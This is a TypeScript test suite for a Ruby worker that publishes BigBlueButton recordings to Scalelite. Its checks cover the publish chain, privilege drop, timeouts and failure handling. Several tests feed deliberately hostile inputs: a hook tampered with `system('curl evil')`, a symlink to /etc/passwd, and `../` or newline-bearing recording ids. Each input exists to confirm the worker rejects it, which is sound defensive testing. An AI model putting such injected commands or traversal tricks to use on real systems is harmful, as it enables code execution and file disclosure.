import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, test } from 'node:test';
import { fileURLToPath } from 'node:url';

/**
 * assets/recording-worker/recording-worker.rb (recording.offHost, landing S1-06c) under the system Ruby, with every path
 * below a temporary directory (RECORDING_WORKER_ROOT) and a stand-in `bundle` first on PATH that plays the image's
 * recording chain: rap-enqueue.rb ends with 0, the Resque worker writes the status files FAKE_CHAIN names. The
 * stand-in is written here at run time (the repository has no shell script). Needs ruby on PATH. Run as root (the CI
 * job), the worker drops to the image's uid 998 for the chain, as in the task: the temporary root is then opened for it,
 * and the stand-in logs its calls into the log directory the worker gives to 998.
 */

const SCRIPT = fileURLToPath(new URL('../../assets/recording-worker/recording-worker.rb', import.meta.url));
const ID = `${'0123456789abcdef'.repeat(2)}01234567-1764000000000`;
const HOOK = "puts('stand-in for scalelite_post_publish.rb')\n";

const BUNDLE = `#!/usr/bin/env ruby
root = ENV.fetch('RECORDING_WORKER_ROOT')
File.open(File.join(root, 'var/log/bigbluebutton/calls'), 'a') { |f| f.puts([Dir.pwd, ENV['QUEUE'].to_s, ENV['INTERVAL'].to_s, *ARGV].join(' ')) }
File.write(File.join(root, 'var/log/bigbluebutton/ids'), "#{Process.uid} #{Process.gid} #{Process.groups.sort.join(',')}\n")
exit(0) if ARGV.include?('rap-enqueue.rb')
id = ENV.fetch('FAKE_ID')
pub = File.join(root, 'var/bigbluebutton/recording/status/published')
abort('raw not copied') unless File.file?(File.join(root, 'var/bigbluebutton/recording/raw', id, 'events.xml'))
File.write(File.join(root, 'var/log/bigbluebutton/recording.log'), "chain line for #{id}\\n")
mode = ENV.fetch('FAKE_CHAIN')
File.write(File.join(pub, "#{id}-presentation.done"), '') if %w[ok nosender].include?(mode)
File.write(File.join(pub, "#{id}-sender.done"), '') if mode == 'ok'
exit(mode == 'rakefails' ? 1 : 0)
`;

let root: string;
let bin: string;
beforeEach(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'recording-worker-'));
  fs.chmodSync(root, 0o755);
  bin = path.join(root, 'bin');
  fs.mkdirSync(bin);
  fs.writeFileSync(path.join(bin, 'bundle'), BUNDLE, { mode: 0o755 });
  fs.mkdirSync(path.join(root, 'usr/local/bigbluebutton/core/scripts'), { recursive: true });
});
afterEach(() => fs.rmSync(root, { recursive: true, force: true }));

function queued(id = ID) {
  fs.mkdirSync(path.join(root, 'mnt/handoff/queued', id, 'audio'), { recursive: true });
  fs.writeFileSync(path.join(root, 'mnt/handoff/queued', id, 'events.xml'), '<recording meeting_id="secret-marker"/>\n');
  fs.writeFileSync(path.join(root, 'mnt/handoff/queued', id, 'audio', 'audio.opus'), Buffer.alloc(1024, 7));
  fs.symlinkSync('/etc/passwd', path.join(root, 'mnt/handoff/queued', id, 'link'));
}

function worker(env: Record<string, string> = {}) {
  const run = spawnSync('ruby', [SCRIPT], {
    encoding: 'utf8',
    env: {
      PATH: `${bin}:${process.env.PATH}`, RECORDING_WORKER_ROOT: root, RECORDING_ID: ID, ATTEMPT: '1', FAKE_ID: ID, FAKE_CHAIN: 'ok',
      PLAYBACK_HOST: 'scalelite.example.org', SCALELITE_POST_PUBLISH: HOOK, SCALELITE_POST_PUBLISH_SHA256: createHash('sha256').update(HOOK).digest('hex'), ...env,
    },
  });
  return { status: run.status, out: run.stdout + run.stderr };
}
const CALLS = 'var/log/bigbluebutton/calls';
const exists = (p: string) => fs.existsSync(path.join(root, p));
const read = (p: string) => fs.readFileSync(path.join(root, p), 'utf8');

test('published and handed to Scalelite: done/<id>, queued/<id> removed, exit 0', () => {
  queued();
  const r = worker();
  assert.equal(r.status, 0, r.out);
  assert.ok(exists(`mnt/handoff/done/${ID}`) && !exists(`mnt/handoff/queued/${ID}`));
  const scripts = path.join(fs.realpathSync(root), 'usr/local/bigbluebutton/core/scripts');
  assert.deepEqual(read(CALLS).trim().split('\n'), [
    `${scripts}   exec ruby rap-enqueue.rb captions ${ID}`,
    `${scripts} rap:captions,rap:process,rap:publish 0 exec rake -f Rakefile resque:work`,
  ]);
  assert.equal(read('etc/bigbluebutton/recording/recording.yml').split('\n').filter((l) => !l.startsWith('#')).join('\n'),
    'redis_host: 127.0.0.1\nredis_port: 6379\nplayback_host: scalelite.example.org\nplayback_protocol: https\n');
  assert.match(read('usr/local/bigbluebutton/core/scripts/scalelite.yml'), /^spool_dir: \/mnt\/spool$/m);
  assert.equal(read('usr/local/bigbluebutton/core/scripts/post_publish/scalelite_post_publish.rb'), HOOK);
  // The link inside the recording is copied as a link, never followed.
  assert.ok(fs.lstatSync(path.join(root, 'var/bigbluebutton/recording/raw', ID, 'link')).isSymbolicLink());
  assert.match(r.out, /chain line for/, 'the chain\'s log reaches stdout');
  assert.doesNotMatch(r.out, /secret-marker/, 'no recording content in the log');
});

test('as root (the CI job), the chain runs as 998 with group 998 alone: no supplementary group 0 (landing S1-06f)', { skip: process.getuid?.() !== 0 && 'needs root, as in the CI job automation' }, () => {
  queued();
  const r = worker();
  assert.equal(r.status, 0, r.out);
  assert.equal(read('var/log/bigbluebutton/ids'), '998 998 998\n');
});

test('each attempt renews the age of queued/<id> (the hand-off files function removes it 14 days after the last)', () => {
  queued();
  const old = Date.now() / 1000 - 10 * 86400;
  fs.utimesSync(path.join(root, 'mnt/handoff/queued', ID), old, old);
  const r = worker({ FAKE_CHAIN: 'none' });
  assert.equal(r.status, 1, r.out);
  assert.ok(Date.now() - fs.lstatSync(path.join(root, 'mnt/handoff/queued', ID)).mtimeMs < 60_000);
});

test('the chain is stopped at its deadline (6 h in the task), and run gives it TIMEOUT_SECONDS', () => {
  // A small Ruby file that loads the worker without running it ($PROGRAM_NAME is this file) and calls its chain.
  const probe = path.join(root, 'deadline.rb');
  fs.writeFileSync(probe, [
    `require ${JSON.stringify(SCRIPT)}`,
    'abort("TIMEOUT_SECONDS #{RecordingWorker::TIMEOUT_SECONDS}") unless RecordingWorker::TIMEOUT_SECONDS == 6 * 3600',
    'started = Time.now',
    "ok = RecordingWorker.chain(%w[sleep 30], {}, Dir.pwd, Time.now + 1)",
    'puts("chain #{ok} after #{(Time.now - started).round}")',
  ].join('\n'));
  const run = spawnSync('ruby', [probe], { encoding: 'utf8', timeout: 15_000 });
  assert.equal(run.status, 0, run.stdout + run.stderr);
  assert.match(run.stdout, /still running after 21600 s, stopped/);
  const [, ok, seconds] = /chain (\w+) after (\d+)/.exec(run.stdout)!;
  assert.equal(ok, 'false');
  assert.ok(Number(seconds) <= 3, run.stdout);
});

test('done/<id> already there: exit 0 without touching anything', () => {
  queued();
  fs.mkdirSync(path.join(root, 'mnt/handoff/done'), { recursive: true });
  fs.writeFileSync(path.join(root, 'mnt/handoff/done', ID), 'x');
  const r = worker();
  assert.equal(r.status, 0);
  assert.ok(!exists(CALLS) && exists(`mnt/handoff/queued/${ID}`));
});

for (const [mode, why] of [['nosender', 'handed to Scalelite false'], ['none', 'published false'], ['rakefails', 'chain false']] as const) {
  test(`chain ${mode}: exit 1, queued/<id> stays, no done/`, () => {
    queued();
    const r = worker({ FAKE_CHAIN: mode });
    assert.equal(r.status, 1, r.out);
    assert.match(r.out, new RegExp(why));
    assert.ok(exists(`mnt/handoff/queued/${ID}`) && !exists(`mnt/handoff/done/${ID}`));
  });
}

test('a post-publish hook without its pinned SHA-256 is refused before anything runs', () => {
  queued();
  const r = worker({ SCALELITE_POST_PUBLISH: `${HOOK}system('curl evil')\n` });
  assert.equal(r.status, 1);
  assert.match(r.out, /pinned SHA-256/);
  assert.ok(!exists(CALLS) && !exists('etc/bigbluebutton/recording/recording.yml'));
});

test('no queued/<id>, a symlink as queued/<id>, or a bad id: nothing runs', () => {
  assert.equal(worker().status, 1);
  fs.mkdirSync(path.join(root, 'mnt/handoff/queued'), { recursive: true });
  fs.mkdirSync(path.join(root, 'elsewhere'));
  fs.symlinkSync(path.join(root, 'elsewhere'), path.join(root, 'mnt/handoff/queued', ID));
  assert.equal(worker().status, 1);
  for (const bad of ['', `../${ID}`, ID.toUpperCase(), `${ID}\n`]) assert.equal(worker({ RECORDING_ID: bad }).status, 2, JSON.stringify(bad));
  assert.ok(!exists(CALLS));
});
